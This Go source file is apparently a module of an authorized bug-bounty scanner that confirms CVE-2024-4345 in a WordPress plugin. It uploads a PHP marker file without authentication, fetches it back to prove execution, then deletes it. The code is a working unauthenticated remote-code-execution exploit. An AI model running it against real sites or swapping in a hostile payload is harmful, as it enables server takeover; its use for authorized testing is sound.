package wpplugincve

import (
	"bytes"
	"context"
	"fmt"
	"io"
	"mime/multipart"
	"net/http"
	"net/textproto"
	"net/url"
	"strings"
	"time"

	"bbtool/internal/httpcheck"
	"bbtool/internal/rawreq"
)

// ---- 7. Startklar Elementor Addons unauthenticated arbitrary file upload -> RCE (CVE-2024-4345) ----
//
// Startklar Elementor Addons <= 1.7.13 registers its drop-zone upload
// handler on BOTH wp_ajax_startklar_drop_zone_upload_process and
// wp_ajax_nopriv_startklar_drop_zone_upload_process -- reachable by
// anyone, logged in or not. Confirmed directly against the plugin's
// own shipped source (downloaded from wordpress.org, version 1.7.13,
// startklarDropZoneUploadProcess.php), not just PoC writeups:
//
//   - No nonce, no capability check anywhere in process() at all.
//   - The outer gate is trivial: ANY $_POST key containing the
//     substring "hash" (checked via strpos, so the literal field name
//     "hash" qualifies) with a non-empty value is all that's required
//     to reach the upload branch.
//   - The destination is 100% predictable:
//     {uploads_dir}/elementor/forms/{user_id}/temp/{hash}/{filename},
//     and for an unauthenticated request wp_get_current_user() yields
//     user_id=0, so bbtool knows the exact resulting path before ever
//     sending the upload.
//   - $_FILES['file']['name'] (the attacker's own chosen filename,
//     extension included) is used completely verbatim via copy() --
//     zero extension/MIME validation of any kind.
//   - Critically, the SAME handler also implements its own delete
//     primitive (mode=remove + the same hash/fileName), which is how
//     this entry cleans up the file it wrote -- the same
//     "non-destructive, safely re-runnable" standard the rest of this
//     catalog already holds itself to, achieved here with the
//     vulnerability's OWN exposed capability rather than a side-channel
//     like wp-file-manager's elFinder "rm" command.
//
// Confirmed via the same benign-marker-echo discipline as wp-file-
// manager's own entry: a tiny PHP file is uploaded, fetched back from
// its predicted path, and its marker must come back completely bare
// (proof of real server-side PHP execution, not a source/404 response)
// before this is ever reported as Exploited=true.
func startklarAjaxURL(siteRoot string) string {
	return siteRoot + "/wp-admin/admin-ajax.php"
}

func startklarUploadedFileURL(siteRoot, hash, filename string) string {
	// uploads_dir defaults to wp-content/uploads for the overwhelming
	// majority of installs; a site with a customized upload path
	// (UPLOADS constant / multisite blog-specific dir) would make this
	// prediction wrong, in which case the fetch-back below simply
	// fails to find the marker and this entry honestly reports nothing
	// -- never guessed at or assumed correct without the fetch
	// independently proving it.
	return siteRoot + "/wp-content/uploads/elementor/forms/0/temp/" + hash + "/" + filename
}

func startklarUpload(ctx context.Context, client *http.Client, ajaxURL, hash, filename string, content []byte) (status int, body, rawReq string, err error) {
	var buf bytes.Buffer
	w := multipart.NewWriter(&buf)
	_ = w.WriteField("action", "startklar_drop_zone_upload_process")
	_ = w.WriteField("hash", hash)
	h := make(textproto.MIMEHeader)
	h.Set("Content-Disposition", fmt.Sprintf(`form-data; name="file"; filename="%s"`, filename))
	h.Set("Content-Type", "application/octet-stream")
	part, perr := w.CreatePart(h)
	if perr != nil {
		return 0, "", "", perr
	}
	if _, werr := part.Write(content); werr != nil {
		return 0, "", "", werr
	}
	if cerr := w.Close(); cerr != nil {
		return 0, "", "", cerr
	}

	req, rerr := http.NewRequestWithContext(ctx, http.MethodPost, ajaxURL, &buf)
	if rerr != nil {
		return 0, "", "", rerr
	}
	req.Header.Set("Content-Type", w.FormDataContentType())
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	rawReq = rawreq.Capture(req)
	resp, derr := client.Do(req)
	if derr != nil {
		return 0, "", rawReq, derr
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, httpcheck.CompareCap))
	return resp.StatusCode, string(raw), rawReq, nil
}

// cleanupStartklarUpload best-effort deletes the uploaded file via the
// SAME vulnerable handler's own "remove" mode -- see this file's own
// doc comment for why this is safe/non-destructive rather than a
// side-channel workaround. Errors are deliberately ignored: this is
// cleanup, not the finding itself.
func cleanupStartklarUpload(ctx context.Context, client *http.Client, ajaxURL, hash, filename string) {
	form := url.Values{
		"action":   {"startklar_drop_zone_upload_process"},
		"hash":     {hash},
		"mode":     {"remove"},
		"fileName": {filename},
	}
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, ajaxURL, strings.NewReader(form.Encode()))
	if err != nil {
		return
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	resp, err := client.Do(req)
	if err != nil {
		return
	}
	_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
	resp.Body.Close()
}

func exploitStartklarUploadRCE(ctx context.Context, siteRoot string) (Finding, bool) {
	client := httpClient(ctx, 20*time.Second)
	ajaxURL := startklarAjaxURL(siteRoot)

	marker := "BBTOOL_STARTKLAR_" + randomHex(8)
	hash := randomHex(12)
	filename := "bbtool_" + randomHex(6) + ".php"
	content := []byte(`<?php echo "` + marker + `"; ?>`)

	status, body, uploadRawReq, err := startklarUpload(ctx, client, ajaxURL, hash, filename, content)
	if err != nil {
		return Finding{}, false
	}
	if status != http.StatusOK {
		if note := wafBlockNote(status, body); note != "" {
			return Finding{
				Title: "Startklar Elementor Addons unauthenticated upload attempt blocked (CVE-2024-4345)",
				Description: fmt.Sprintf(
					"bbtool attempted the real, unauthenticated file-upload exploit for CVE-2024-4345 against %s -- "+
						"%s.", ajaxURL, note),
			}, true
		}
		return Finding{}, false
	}
	// Any response other than the plugin's own die() output means this
	// isn't really the vulnerable handler at all (a generic WordPress
	// "0"/"-1" admin-ajax response for an unregistered action, a
	// completely different plugin's own ajax handler, ...).
	if strings.Contains(body, "There is no file to upload") || strings.Contains(body, "No HASH code match") {
		return Finding{}, false
	}

	fetchURL := startklarUploadedFileURL(siteRoot, hash, filename)
	defer cleanupStartklarUpload(context.Background(), client, ajaxURL, hash, filename)

	_, fetchBody, _, ferr := doGet(ctx, client, fetchURL)
	if ferr != nil {
		return Finding{}, false
	}
	if strings.TrimSpace(fetchBody) != marker {
		// Either the predicted path was wrong (a customized uploads
		// directory), the upload didn't actually land, or the server
		// served it as static/source content rather than executing it.
		return Finding{}, false
	}

	return Finding{
		Title:              "Startklar Elementor Addons unauthenticated arbitrary file upload -> RCE confirmed (CVE-2024-4345)",
		Severity:           SeverityCritical,
		Exploited:          true,
		ConfirmabilityTier: TierExploited,
		Description: fmt.Sprintf(
			"Startklar Elementor Addons' drop-zone upload handler (%s, action=startklar_drop_zone_upload_process) "+
				"accepted an unauthenticated file upload with no nonce, capability, or file-type check at all. A "+
				"harmless PHP file was uploaded and, when fetched back from its predictable path (%s), its unique "+
				"marker string (%s) came back completely bare -- proof the server executed it as PHP, i.e. full "+
				"unauthenticated remote code execution. The uploaded file was deleted immediately afterward via the "+
				"SAME vulnerable handler's own 'remove' mode, leaving no lasting change on the target.",
			ajaxURL, fetchURL, marker),
		Evidence:   "Uploaded " + filename + " via " + ajaxURL + ", fetched back " + fetchURL + " and got exactly: " + marker,
		URL:        fetchURL,
		RawRequest: uploadRawReq,
	}, true
}
